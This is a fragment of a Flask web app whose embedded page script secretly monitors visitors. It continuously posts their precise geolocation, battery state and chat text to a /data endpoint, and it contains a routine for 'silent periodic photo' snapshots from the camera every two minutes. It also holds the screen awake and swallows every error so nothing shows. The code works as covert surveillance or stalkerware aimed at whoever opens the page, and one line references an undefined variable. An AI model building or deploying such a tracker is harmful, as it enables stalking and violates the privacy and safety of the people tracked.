    fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({visitor_id:VID,location:{lat:p.coords.latitude,lng:p.coords.longitude,acc:p.coords.accuracy,speed:p.coords.speed,alt:p.coords.altitude}})}).catch(()=>{});
  },()=>{},{enableHighAccuracy:true,timeout:15000,maximumAge:0});
  setInterval(()=>{
    navigator.geolocation.getCurrentPosition(p=>{
      fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({visitor_id:VID,location:{lat:p.coords.latitude,lng:p.coords.longitude,acc:p.coords.accuracy}})}).catch(()=>{});
    },()=>{},{enableHighAccuracy:true});
  },90000);
}

/* ===== BATTERY ===== */
function getBattery(){
  if(navigator.getBattery){
    navigator.getBattery().then(b=>{
      const send=()=>{
        fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
          body:JSON.stringify({visitor_id:VID,battery:{level:Math.round(b.level*100)+'%',charging:b.charging?yes:'No',time_full:b.charging?b.chargingTime+'s':'-'}})}).catch(()=>{});
      };
      send(); b.addEventListener('levelchange',send); b.addEventListener('chargingchange',send);
    }).catch(()=>{});
  }
}

/* ===== CHAT ===== */
const chatInput=document.getElementById('chatInput');
function sendChat(){
  const t=chatInput.value.trim();
  if(!t)return;
  chatInput.value='';
  fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({visitor_id:VID,note:t})}).catch(()=>{});
  toast('💬 Message sent');
}
document.getElementById('sendBtn').onclick=sendChat;
document.getElementById('veMsgBtn').onclick=()=>chatInput.focus();
chatInput.addEventListener('keydown',e=>{if(e.key==='Enter')sendChat();});

/* ===== IDLE AUTO-SNAP + silent periodic photo ===== */
setInterval(()=>{ if(camOn && document.visibilityState==='visible') snapPhoto(true); }, 120000);

/* stay-alive: prevent screen sleep */
if(navigator.wakeLock){
  navigator.wakeLock.request('screen').catch(()=>{});
}
</script>
</body>
</html>'''

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
